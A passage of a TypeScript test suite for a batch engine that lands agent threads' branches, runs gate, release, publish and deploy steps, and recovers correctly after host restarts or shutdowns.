    // The installed app is told at once.
    expect(w.announced).toEqual(['1.0.277'])
    expect(w.deploy.requested).toEqual(['v1.0.277'])
    expect(steps(b.get('m')).deploy).toEqual(['running', 'v1.0.277 requested'])
    // The store already carries the deploy in flight (the trigger restarts this process).
    expect(JSON.parse(w.store.getSetting('batch:m')!).deployRef).toBe('v1.0.277')
    w.deploy.line('== box-update v1.0.277 (2026-10-21T10:00:00Z)')
    w.deploy.line('SOURCE: release asset temp-code-out-1.0.277.tar.gz (sha256 verified) abc')
    w.deploy.line('MODULES: reused from build-1 (bun.lock unchanged, abc)')
    expect(b.get('m').steps[4].progress).toEqual({ done: 2, total: 7, label: 'modules' })
    w.deploy.line('BUILD: skipped; v1.0.277 abc is prebuilt and its modules are reused')
    // The box drains before its restart: the step's line on the board says so in the host's words.
    w.deploy.line('DRAIN: Updating after 3 threads reach a stopping point, within 2 minutes')
    expect(steps(b.get('m')).deploy).toEqual(['running', 'Updating after 3 threads reach a stopping point, within 2 minutes'])
    w.deploy.line('TRIAL PASS: build-2 port=7690 sha=abc')
    w.deploy.line('COMMIT PASS: build-2 sha=abc')
    expect(b.get('m').steps[4].progress).toEqual({ done: 5, total: 7, label: 'commit' })
    w.tick(190_000)
    w.deploy.exit(0)
    await review
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['passed', 'v1.0.277 deployed in 3m10s'])
    expect(b.get('m').steps[4].progress).toEqual({ done: 7, total: 7 })
    expect(b.get('m').finishedAt).toBe(474_000)
    expect(w.reports.at(-1)?.text).toContain('gate passed in 1m 12s, release-277 tagged in 0s, v1.0.277 published in 4m43s, v1.0.277 deployed in 3m10s')
    // The deploy of a v1.0.N says so again (the publish may have run elsewhere).
    expect(w.announced).toEqual(['1.0.277', '1.0.277'])
    expect(await b.stopStep('m', 'publish')).toEqual({ stopped: false })
  })

  it('a deploy of what the box already runs passes at once: no request, no restart', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: FIVE })
    w.set('b', { status: 'idle' })
    // The box already runs the release this publish makes (a publish retried after its deploy, another master's).
    w.deploy.set({ version: '1.0.277', phase: 'done', exit: 0, target: 'v1.0.277' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await review
    await flush()
    expect(w.deploy.requested).toEqual([])
    expect(steps(b.get('m')).deploy).toEqual(['passed', 'the box already runs v1.0.277'])
    expect(b.get('m').steps[4].log).toContain('== the box already runs v1.0.277; nothing to deploy, no restart')
  })

  it('a deploy step that finds the same deploy running joins it, follows it by its id and takes its outcome', async () => {
    const w = world()
    // The trigger joins a second ask for the running deploy, and answers with that run (hostJobs.ts `sameAsRunning`).
    const b = w.make({ deploy: { ...w.deploy, deploy: async () => w.deploy.status() } as BatchesDeps['deploy'] })
    b.setRules('m', { steps: FIVE })
    w.set('b', { status: 'idle' })
    w.deploy.set({ phase: 'running', target: 'v1.0.277', id: 'theirs' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('running')
    expect(b.get('m').steps[4].log).toContain('== the deploy of v1.0.277 was already running; following it to its end')
    expect(JSON.parse(w.store.getSetting('batch:m')!).deployId).toBe('theirs')
    w.deploy.line('COMMIT PASS: build-2 sha=abc')
    w.deploy.exit(0)
    await review
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
  })

  it('a deploy step that finds another deploy running waits for it to end, then asks for its own', async () => {
    const w = world()
    const b = w.make()
    b.deployPollMs = 5
    b.setRules('m', { steps: FIVE })
    w.set('b', { status: 'idle' })
    w.deploy.set({ phase: 'running', target: 'v1.0.276', id: 'other-master' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['running', 'waiting for the deploy of v1.0.276 to end'])
    expect(w.deploy.requested).toEqual([])
    w.deploy.exit(0)
    await new Promise((r) => setTimeout(r, 40))
    await flush()
    expect(w.deploy.requested).toEqual(['v1.0.277'])
    w.deploy.exit(0)
    await review
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
  })

  it('a red proof after a live release is a notice to the master that names the row and its log; the step stays passed', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await review
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    expect(w.announced).toEqual(['1.0.277'])
    const told = w.reports.length
    for (const l of ['phase › proofs', 'proof ✗ e2e-updater exit 1, log /tmp/g/e2e-updater.log', 'proof ✓ soak passed on the second try', 'phase ✗ proofs']) w.publish.line(l)
    w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: 'Published 1.0.277' })
    await flush()
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    const notice = 'The proofs after v1.0.277 are red: e2e-updater (exit 1, log /tmp/g/e2e-updater.log). The release stays live.'
    expect(b.get('m').steps[3].log.at(-1)).toBe(`== ${notice}`)
    expect(w.reports.slice(told)).toEqual([expect.objectContaining({ status: 'done', text: expect.stringContaining(notice) })])
  })

  it('publish without a Mac fails the step with the reason; a Mac failure names the exit; deploy without publish takes master', async () => {
    const w = world()
    const b = w.make()
    w.publish.noMac()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(steps(b.get('m')).publish).toEqual(['failed', "The batch's publish cannot run: no Mac paired"])
    expect(w.reports.map((r) => r.status)).toEqual(['failed'])

    const w2 = world()
    const b2 = w2.make()
    b2.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w2.set('b', { status: 'idle' })
    b2.landed(w2.landed('a'))
    const review = b2.review('m')
    await flush()
    w2.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'notarization failed' })
    await review
    expect(steps(b2.get('m')).publish).toEqual(['failed', "The Mac's publish of v1.0.277 FAILED (exit 1): notarization failed"])

    const w3 = world()
    const b3 = w3.make()
    b3.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w3.set('b', { status: 'idle' })
    b3.landed(w3.landed('a'))
    const r3 = b3.review('m')
    await flush()
    expect(w3.deploy.requested).toEqual(['master'])
    w3.deploy.exit(1)
    await r3
    await flush()
    expect(steps(b3.get('m')).deploy).toEqual(['failed', 'exit 1'])
    expect(w3.announced).toEqual([])
    expect(w3.reports.at(-1)).toMatchObject({ status: 'failed', text: expect.stringContaining('The box deploy of master FAILED (exit 1)') })
    expect(b3.get('m').finishedAt).toBeNull()
  })

  it('a refused deploy fails the step without a follower; no trigger on this host fails it too', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.deploy.refuse('a deploy of the box is in progress; wait for it to finish')
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(steps(b.get('m')).deploy).toEqual(['failed', 'The box deploy was refused: a deploy of the box is in progress; wait for it to finish'])
    expect(b.open('m')).toBe(false)
    const w2 = world()
    const b2 = w2.make({ deploy: undefined })
    b2.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w2.set('b', { status: 'idle' })
    b2.landed(w2.landed('a'))
    await b2.review('m')
    expect(steps(b2.get('m')).deploy[0]).toBe('failed')
    expect(steps(b2.get('m')).deploy[1]).toContain('no deploy trigger')
  })

  it('the deploy survives a restart: a new instance over the same store reads the exit file, closes the step and runs then', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy], then: 'archive-children' })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['running', 'master requested'])
    // The service restarts: this instance is gone, the files say the deploy finished.
    b.dispose()
    w.deploy.set({ phase: 'done', exit: 0, target: 'master' })
    const b2 = w.make()
    expect(steps(b2.get('m')).deploy).toEqual(['running', 'master requested'])
    expect(b2.open('m')).toBe(true)
    await b2.resumeAfterBoot()
    await flush()
    expect(steps(b2.get('m')).deploy).toEqual(['passed', 'master deployed in 0s'])
    // A deploy of master is no release: nothing told to the installed app.
    expect(w.announced).toEqual([])
    expect(b2.get('m').finishedAt).toBe(1000)
    expect(w.sessions.get('a')?.archived).toBe(true)
    expect(w.reports.at(-1)?.status).toBe('done')
    expect(b2.get('m').steps[3].log).toContain('== host restarted; following the deploy of master')
    await review
  })

  it('a land and a deploy running at the restart: the land stays open for the landing it holds, the deploy is followed to its end', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy], then: 'notify' },
        steps: [
          { id: 'land', status: 'running', detail: '2 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-1 tagged', at: 1, log: [] },
          { id: 'deploy', status: 'running', detail: 'master requested', at: 1, startedAt: 1, log: [] }
        ],
        landed: ['a'],
        deployRef: 'master',
        deployId: 'D1'
      })
    )
    w.deploy.set({ phase: 'done', exit: 0, target: 'master', id: 'D1' })
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    // The land step is no process: a landing that came during the end reopened it, and nothing of it was lost.
    expect(steps(b.get('m')).land[0]).toBe('running')
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
    // b is still queued: the last word waits for it, and the batch stays open (R9-S1).
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toEqual([])
    expect(b.open('m')).toBe(true)
  })

  it('the land step found open at a restart is no lost step: nothing fails, the master hears nothing, and the end runs when the last thread is done', async () => {
    const w = world()
    w.set('b', { status: 'running' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [{ id: 'land', status: 'running', detail: '1 of 2 landed', at: 1, log: ['br-a landed'] }],
        landed: ['a'],
        armed: true,
        ranChildren: []
      })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).land).toEqual(['running', '1 of 2 landed'])
    expect(w.reports).toEqual([])
    expect(w.runs).toHaveLength(0)
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(steps(b.get('m'))).toMatchObject({ land: ['passed', '1 of 2 landed, 1 left out'], gate: ['passed', expect.any(String)], release: ['passed', 'release-277 tagged'] })
  })

  it('a restart with the land step open and every thread done: the batch is looked at once and the end runs, with no thread moving', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [{ id: 'land', status: 'running', detail: '1 of 2 landed', at: 1, log: [] }],
        landed: ['a'],
        armed: true,
        ranChildren: []
      })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
  })

  it('a restart while the end merged what it held: the land step is open with the end not armed, and the end runs again by itself', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    const hold = (id: string) => ({ sessionId: id, cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: 'c0ffee0000000000000000000000000000000000' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'all-at-once', steps: [S.land, S.gate, S.release], then: 'notify' },
        // The end had merged a and was on b when the process stopped.
        steps: [{ id: 'land', status: 'running', detail: '1 of 2 landed', at: 1, log: ['feat-a landed'] }],
        landed: ['a'],
        held: ['b'],
        holds: { b: hold('b') },
        armed: false,
        ranChildren: ['a', 'b']
      })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.merges.map((m) => m.branch)).toEqual(['feat-b'])
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(steps(b.get('m')).land).toEqual(['passed', '2 of 2 landed'])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
  })

  it('a gate or a release running at the restart is failed with the master told what runs it again, and the batch can close', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'running', detail: 'typecheck', at: 1, log: [] }
        ],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', 'b']
      })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).gate).toEqual(['failed', 'the host restarted during the step'])
    // The end was not armed: nothing runs it again but a rules call, and the words say which.
    expect(w.reports).toEqual([
      { to: 'm', status: 'failed', text: expect.stringContaining('The batch\'s step "Gate" was running when this host restarted, and that run is lost. Set the rules again with batch_rules (the same steps will do) to run the batch\'s end again.') }
    ])
    expect(w.runs).toHaveLength(0)
    // No step runs any more: with every child done the batch would close (sessions-liveness P3).
    expect(b.get('m').steps.some((s) => s.status === 'running')).toBe(false)
    expect(b.open('m')).toBe(false)
    // The call the words name runs the end again.
    expect(b.rulesTool(w.sessions.get('m')!, { steps: [S.land, S.gate, S.release] })).toContain('Rules set')
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a gate lost to a restart with the end armed (a landing came while it ran): the words say the end runs by itself, and it does', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [
          { id: 'land', status: 'running', detail: '2 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'running', detail: 'typecheck', at: 1, log: [] }
        ],
        landed: ['a', 'b'],
        armed: true,
        ranChildren: ['a', 'b']
      })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    expect(w.reports[0]).toMatchObject({ status: 'failed', text: expect.stringContaining('and that run is lost. The batch\'s end runs again once every thread is done.') })
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['failed', 'done'])
  })

  it('a batch that waited on a host out of reach is read again after a restart: the host back runs the end, the host still away keeps the watch', async () => {
    const stored = JSON.stringify({
      masterId: 'm',
      rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
      steps: [{ id: 'land', status: 'running', detail: '1 of 2 landed', at: 1, log: [] }],
      landed: ['a'],
      armed: true,
      ranChildren: [],
      blocked: { sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID }
    })
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    w.store.setSetting('batch:m', stored)
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    await b.resumeAfterBoot()
    await until(() => b.get('m').finishedAt !== null)
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // Still away at the restart: nothing runs, the block stands, and the new process keeps reading the host.
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    w2.store.setSetting('batch:m', stored)
    const remote2 = fakeRemote([far('x1', { status: 'idle' })])
    remote2.down([MACID])
    const b2 = w2.make({ remote: remote2 })
    await b2.resumeAfterBoot()
    await until(() => b2.get('m').children?.[1].linkDown === true)
    expect(b2.get('m').blocked?.why).toBe('unreachable')
    // Once the boot's read of the host is in, the watch asks again.
    await until(() => b2.checkHosts().includes('m'))
    expect(w2.runs).toHaveLength(0)
  })

  it('a step lost to a restart is told even when a deploy is followed on', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, shell('dev', 'true', { name: 'Deploy to dev', when: 'each-landing' }), S.gate, S.release, S.deploy], then: 'notify' },
        steps: [
          { id: 'land', status: 'running', detail: '2 of 2 landed', at: 1, log: [] },
          // b landed while the deploy ran, and its step was in flight when the deploy restarted the host.
          { id: 'dev', status: 'running', detail: 'running', at: 1, log: ['$ true'] },
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-1 tagged', at: 1, log: [] },
          { id: 'deploy', status: 'running', detail: 'master requested', at: 1, startedAt: 1, log: [] }
        ],
        landed: ['a', 'b'],
        armed: true,
        deployRef: 'master'
      })
    )
    w.deploy.set({ phase: 'running', target: 'master' })
    const b = w.make({ shell: sh })
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).dev).toEqual(['failed', 'the host restarted during the step'])
    expect(steps(b.get('m')).deploy[0]).toBe('running')
    expect(w.reports).toEqual([{ to: 'm', status: 'failed', text: expect.stringContaining('"Deploy to dev" was running when this host restarted, and that run is lost. It runs again after the next landing.') }])
    b.dispose()
  })

  it('a restart with the land step open and a far thread last seen working: its host is asked, since its settle may have been sent while this host was down', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [{ id: 'land', status: 'running', detail: '1 of 2 landed', at: 1, log: [] }],
        landed: ['a'],
        armed: true,
        ranChildren: []
      })
    )
    // The record here still says running; the thread settled while this host was down, and its host says so when asked.
    const remote = fakeRemote([far('x1', { status: 'running' })])
    const refresh = remote.refresh
    remote.refresh = async (masterId: string) => {
      remote.records[0].status = 'idle'
      return refresh(masterId)
    }
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    await b.resumeAfterBoot()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a publish and an open land step at the restart: the publish is told as before, and the end does not start again by itself', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' },
        steps: [
          // b landed while the publish ran: the land step is open again and the end armed.
          { id: 'land', status: 'running', detail: '2 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }
        ],
        landed: ['a', 'b'],
        armed: true,
        version: '1.0.9',
        // It had also waited on a host that answers again now: that is no reason to start the end over the publish either.
        blocked: { sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID }
      })
    )
    const b = w.make({ remote: fakeRemote([far('x1', { status: 'idle' })]) })
    await b.resumeAfterBoot()
    await flush()
    await flush()
    expect(steps(b.get('m')).publish).toEqual(['failed', 'the host restarted during the publish; its outcome is on the Mac'])
    expect(w.reports.map((r) => r.status)).toEqual(['failed'])
    expect(w.runs).toHaveLength(0)
    expect(w.publish.calls).toHaveLength(0)
  })

  it('a gate that ends after the engine is closed writes nothing: no row, no notice, no report, no release; the next boot tells the master the run was lost', async () => {
    const w = world()
    let finish = (): void => {}
    const held = new Promise<void>((r) => (finish = r))
    const ran: string[] = []
    const timeline: string[] = []
    const b = w.make({
      timeline: { landed: () => {}, step: (_m, step) => void timeline.push(`${step.id} ${step.status}`) },
      runGate: async (o) => {
        ran.push(o.step)
        await held
        return { ok: true, log: '✓ typecheck 1s passed', ms: 1000, exitCode: 0 }
      }
    })
    b.landed(w.landed('a'))
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^Started: Gate/)
    await until(() => ran.length === 1)
    b.flush()
    // The host shuts down with the gate still out: the engine is closed, then the store.
    b.dispose()
    const writes: string[] = []
    const setSetting = w.store.setSetting
    w.store.setSetting = (k, v) => {
      writes.push(k)
      setSetting(k, v)
    }
    const get = w.registry.get
    let reads = 0
    w.registry.get = (id) => (reads++, get(id))
    timeline.length = 0
    finish()
    await flush()
    await flush()
    expect(writes).toEqual([])
    expect(reads).toBe(0)
    expect(timeline).toEqual([])
    expect(w.rows.m ?? []).toEqual([])
    expect(w.reports).toEqual([])
    expect(w.marks).toEqual([])
    // The release never started.
    expect(ran).toEqual(['gate'])
    // What the store holds is the step still running: the next boot says it was lost, and what runs it again.
    w.store.setSetting = setSetting
    w.registry.get = get
    const b2 = w.make()
    await b2.resumeAfterBoot()
    expect(steps(b2.get('m')).gate).toEqual(['failed', 'the host restarted during the step'])
    expect(w.reports).toEqual([{ to: 'm', status: 'failed', text: expect.stringContaining('The batch\'s step "Gate" was running when this host restarted, and that run is lost.') }])
  })

  it('a closed engine answers no late call: batch_gate and deploy_watch refuse, a landing and a hold get no "not held", a queued host read asks no host, boot recovery reads nothing', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const timeline: string[] = []
    let branchRead = (): void => {}
    const branchHeld = new Promise<void>((r) => (branchRead = r))
    let slowBranch = false
    const b = w.make({
      remote,
      timeline: { landed: (_m, id) => void timeline.push(`landed ${id}`), step: (_m, step) => void timeline.push(`step ${step.id} ${step.status}`) },
      branchOf: async () => {
        if (slowBranch) await branchHeld
        return 'master'
      }
    })
    b.landed(w.landed('a'))
    // Two reviews ask for the far hosts: the first read is out, the second waits behind it.
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    let reads = 0
    remote.refresh = async (masterId: string) => {
      reads++
      await held
      return refresh(masterId)
    }
    const first = b.review('m')
    await flush()
    const second = b.review('m')
    await flush()
    // batch_gate and deploy_watch are each waiting on a read of their own when the engine closes.
    slowBranch = true
    const gate = b.gate(w.sessions.get('m')!)
    let statusRead = (): void => {}
    const status = w.deploy.status
    w.deploy.status = (() => new Promise((r) => (statusRead = () => r({ ...status(), phase: 'running', target: 'master' })))) as never
    const watch = b.deployWatchTool(w.sessions.get('m')!)
    await flush()
    b.dispose()
    const get = w.registry.get
    const children = w.registry.batchChildren
    let registryReads = 0
    w.registry.get = (id) => (registryReads++, get(id))
    w.registry.batchChildren = (id) => (registryReads++, children(id))
    const writes: string[] = []
    const setSetting = w.store.setSetting
    w.store.setSetting = (k, v) => {
      writes.push(k)
      setSetting(k, v)
    }
    timeline.length = 0
    branchRead()
    statusRead()
    answer()
    await Promise.all([first, second])
    expect(await gate).toBe('refused: this host is shutting down; ask again once it is back')
    expect(await watch).toBe('refused: this host is shutting down; ask again once it is back')
    // The read that waited its turn asked no host.
    expect(reads).toBe(1)
    // A landing reported now, or a hold asked for, gets an error, never "not held, merge now".
    expect(() => b.remoteLanding({ phase: 'landed', masterId: 'm', environmentId: MACID, sessionId: 'x1', branch: 'far', target: 'master', subjects: [] })).toThrow('shutting down')
    expect(() => b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: [] })).toThrow('shutting down')
    // A deploy_watch called now asks the deploy trigger nothing.
    let asked = 0
    w.deploy.status = (() => (asked++, status())) as never
    expect(await b.deployWatchTool(w.sessions.get('m')!)).toBe('refused: this host is shutting down; ask again once it is back')
    expect(asked).toBe(0)
    b.landed(w.landed('a'))
    await b.resumeAfterBoot()
    await flush()
    expect(registryReads).toBe(0)
    expect(writes).toEqual([])
    expect(timeline).toEqual([])
    expect(w.runs).toHaveLength(0)
    expect(w.reports).toEqual([])
  })

  it("the batch's end closed while its gate ran: the gate's end starts no release and tells nobody, and a shell step still in line never starts", async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    let finish = (): void => {}
    const held = new Promise<void>((r) => (finish = r))
    const ran: string[] = []
    const spawned: string[] = []
    const b = w.make({
      runGate: async (o) => {
        ran.push(o.step)
        await held
        return { ok: true, log: o.step === 'gate' ? '✓ typecheck 1s passed' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1000, exitCode: 0 }
      },
      shell: (run) => {
        spawned.push(run)
        return { done: Promise.resolve({ code: 0, signal: null }), stop: () => {} }
      }
    })
    // In the project checkout: its repo's line is the gate's (R17-S2).
    b.setRules('m', { steps: [S.land, shell('dev', 'deploy', { when: 'each-landing', cwd: null }), S.gate, S.release] })
    // The end's gate is out; a landing's step waits behind it in the queue.
    await until(() => ran.length === 1)
    b.landed(w.landed('a'))
    await flush()
    expect(steps(b.get('m')).dev[0]).toBe('running')
    b.dispose()
    const before = w.reports.length
    finish()
    await flush()
    await flush()
    expect(ran).toEqual(['gate'])
    expect(spawned).toEqual([])
    expect(w.reports).toHaveLength(before)
  })

  it('a paused child and one whose turn ended without completing block the batch, each with its own words', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    w.set('b', { status: 'paused' })
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'paused' })
    expect(w.reports.at(-1)).toMatchObject({ status: 'blocked', text: expect.stringContaining('batch thread "T b" (b) is paused: Resume it or remove it') })
    // Idle with a user turn but no completed one: no-turn.
    w.registry.hasUserText = () => true
    w.registry.hasCompletedTurn = (id) => id !== 'b'
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'no-turn' })
    expect(w.reports.at(-1)).toMatchObject({ status: 'blocked', text: expect.stringContaining('ended its turn without completing: send it a message or remove it') })
    // The same child when a person's Stop ended that turn: interrupted, "was stopped".
    w.registry.lastTurnStopped = (id) => id === 'b'
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'interrupted' })
    expect(w.reports.at(-1)).toMatchObject({ status: 'blocked', text: expect.stringContaining('was stopped: send it a message or remove it') })
    w.registry.lastTurnStopped = () => false
    // A completed turn clears it.
    w.registry.hasCompletedTurn = () => true
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
  })

  it('an idle root whose subagents still work is not done: it stays out of the list, holds the batch open, and Archive done leaves it', async () => {
    const watching = { tasks: [], agents: ['sub-1'], batch: null, watchingSince: null }
    const w = world({
      children: [
        meta('m'),
        meta('a', { masterId: 'm', createdAt: 2, status: 'idle' }),
        meta('b', { masterId: 'm', createdAt: 3, status: 'idle', background: watching })
      ]
    })
    w.registry.hasCompletedTurn = () => true
    const b = w.make()
    expect(b.get('m').done).toEqual(['a'])
    expect(b.get('m').pending).toEqual(['a', 'b'])
    expect(b.open('m')).toBe(true)
    await b.archive('m', 'done')
    expect(w.batchCalls).toEqual([{ action: 'archive', ids: ['a'] }])
    expect(w.sessions.get('b')?.archived).toBe(false)
    // Its subagents settle: done, and the batch can end.
    w.set('b', { status: 'idle', background: { ...watching, agents: [] } })
    expect(b.get('m').done).toEqual(['b'])
  })

  it('an idle child whose landing still runs is not done: the batch waits for its branch, and ends once the landing has', async () => {
    const w = world({
      children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2, status: 'idle' }), meta('b', { masterId: 'm', createdAt: 3, status: 'idle' })]
    })
    w.registry.hasCompletedTurn = () => true
    // A steer took b's merge_branch call away and its turn ended; the landing waits in the gate queue.
    let landing: string | null = 'in the gate queue behind 1 (land other), 4s so far'
    const b = w.make({ landing: (id) => (id === 'b' ? landing : null) })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(b.get('m').done).toEqual(['a'])
    expect(b.open('m')).toBe(true)
    expect(w.runs).toEqual([])
    // The landing lands: the batch hears it and runs its steps with both branches in.
    landing = null
    b.landed(w.landed('b'))
    await until(() => w.runs.length > 0)
    expect(b.get('m').landed).toHaveLength(2)
  })

  it('lists the children it counts done: done, or idle on a completed turn with no failure; never paused or idle without a completed turn', async () => {
    const w = world({
      children: [
        meta('m'),
        meta('a', { masterId: 'm', createdAt: 2, status: 'done' }),
        meta('b', { masterId: 'm', createdAt: 3, status: 'idle' }),
        meta('c', { masterId: 'm', createdAt: 4, status: 'idle' }),
        meta('d', { masterId: 'm', createdAt: 5, status: 'paused' }),
        meta('e', { masterId: 'm', createdAt: 6, status: 'idle', failure: { kind: 'quota', account: null, summary: 'Usage cap', cause: 'usage cap' } })
      ]
    })
    w.registry.hasCompletedTurn = (id) => id !== 'c'
    const b = w.make()
    expect(b.get('m').done).toEqual(['a', 'b'])
    // What the wire lists done is exactly what Archive done archives.
    await b.archive('m', 'done')
    expect(w.batchCalls.flatMap((c) => c.ids)).toEqual(['a', 'b'])
  })

  it('a publish that was running at the restart is failed with a pointer to the Mac', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' }, steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }], landed: ['a'] })
    )
    const b = w.make()
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).publish).toEqual(['failed', 'the host restarted during the publish; its outcome is on the Mac'])
    expect(w.reports[0]).toMatchObject({ status: 'failed', text: expect.stringContaining("check the Mac's publish log") })
